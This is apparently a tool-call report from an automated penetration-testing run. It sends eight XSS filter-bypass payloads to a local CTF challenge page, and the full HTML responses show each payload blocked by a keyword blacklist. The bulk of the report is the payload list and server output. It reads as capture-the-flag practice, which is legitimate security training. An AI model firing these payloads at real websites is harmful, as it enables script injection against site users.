# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-2
- **Identifier**: batch_non_blacklist_xss_vector
- **Call ID**: 3ETOp4RPbO4g0wKMFZJ0dtPv8iz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32828
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |
    /page?name=%22%3E%3Csvg+onload%3Dprompt(%27XSS%27)%3E
    /page?name=%22%3E%3Cdetails+open+ontoggle%3Dconfirm(%27XSS%27)%3E
    /page?name=%22%3E%3Cbody+onpageshow%3Dprompt(%27XSS%27)%3E
    /page?name=%22%3E%3Cmarquee+onstart%3Dprompt(%27XSS%27)%3E
    /page?name=%22%3E%3Cinput+onfocus%3Dprompt(%27XSS%27)+autofocus%3E
    /page?name=%22%3E%3Ca+href%3Djavascript:prompt(%27XSS%27)%3Eclick%3C/a%3E
    /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3E%3Cimg+src%3Dx+onerror%3Dprompt(%27XSS%27)%3E
    /page?name=%22%3E%3Ciframe+srcdoc%3D%22%3Cscript%3Eprompt(%27XSS%27)%3C/script%3E%22%3E
redirect-times: 3
regexp-match: (?i)(Sorry you can't use|flag\{|CTF)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/8] /page?name=%22%3E%3Csvg+onload%3Dprompt(%27XSS%27)%3E -> Status: 200, Size: 810 bytes
[info] [3/8] /page?name=%22%3E%3Cbody+onpageshow%3Dprompt(%27XSS%27)%3E -> Status: 200, Size: 810 bytes
[info] [2/8] /page?name=%22%3E%3Cdetails+open+ontoggle%3Dconfirm(%27XSS%27)%3E -> Status: 200, Size: 810 bytes
[info] [4/8] /page?name=%22%3E%3Cmarquee+onstart%3Dprompt(%27XSS%27)%3E -> Status: 200, Size: 810 bytes
[info] [5/8] /page?name=%22%3E%3Cinput+onfocus%3Dprompt(%27XSS%27)+autofocus%3E -> Status: 200, Size: 810 bytes
[info] [6/8] /page?name=%22%3E%3Ca+href%3Djavascript:prompt(%27XSS%27)%3Eclick%3C/a%3E -> Status: 200, Size: 815 bytes
[info] [7/8] /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3E%3Cimg+src%3Dx+onerror%3Dprompt(%27XSS%27)%3E -> Status: 200, Size: 816 bytes
[info] [8/8] /page?name=%22%3E%3Ciframe+srcdoc%3D%22%3Cscript%3Eprompt(%27XSS%27)%3C/script%3E%22%3E -> Status: 200, Size: 815 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Request #1: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #3: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #2: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #5: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #4: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #6: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #7: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Request #8: Found regexp '(?i)(Sorry you can't use|flag\{|CTF)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4026269242.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%22%3E%3Csvg+onload%3Dprompt(%27XSS%27)%3E
Status: 200
Size: 810 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 810


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #3 ---
Path: /page?name=%22%3E%3Cbody+onpageshow%3Dprompt(%27XSS%27)%3E
Status: 200
Size: 810 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 810


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #2 ---
Path: /page?name=%22%3E%3Cdetails+open+ontoggle%3Dconfirm(%27XSS%27)%3E
Status: 200
Size: 810 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 810


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #5 ---
Path: /page?name=%22%3E%3Cinput+onfocus%3Dprompt(%27XSS%27)+autofocus%3E
Status: 200
Size: 810 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 810


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #4 ---
Path: /page?name=%22%3E%3Cmarquee+onstart%3Dprompt(%27XSS%27)%3E
Status: 200
Size: 810 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 810


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #6 ---
Path: /page?name=%22%3E%3Ca+href%3Djavascript:prompt(%27XSS%27)%3Eclick%3C/a%3E
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'script'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~              
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #7 ---
Path: /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3E%3Cimg+src%3Dx+onerror%3Dprompt(%27XSS%27)%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onerror'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'onerror'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~               
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #8 ---
Path: /page?name=%22%3E%3Ciframe+srcdoc%3D%22%3Cscript%3Eprompt(%27XSS%27)%3C/script%3E%22%3E
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:47:52 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(Sorry you can't use|flag\{|CTF)]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'script'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~              
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%22%3E%3Csvg+onload%3Dprompt(%27XS...   200      810       
[info] 3      /page?name=%22%3E%3Cbody+onpageshow%3Dprompt(...   200      810       
[info] 2      /page?name=%22%3E%3Cdetails+open+ontoggle%3Dc...   200      810       
[info] 5      /page?name=%22%3E%3Cinput+onfocus%3Dprompt(%2...   200      810       
[info] 4      /page?name=%22%3E%3Cmarquee+onstart%3Dprompt(...   200      810       
[info] 6      /page?name=%22%3E%3Ca+href%3Djavascript:promp...   200      815       
[info] 7      /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctabl...   200      816       
[info] 8      /page?name=%22%3E%3Ciframe+srcdoc%3D%22%3Cscr...   200      815       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
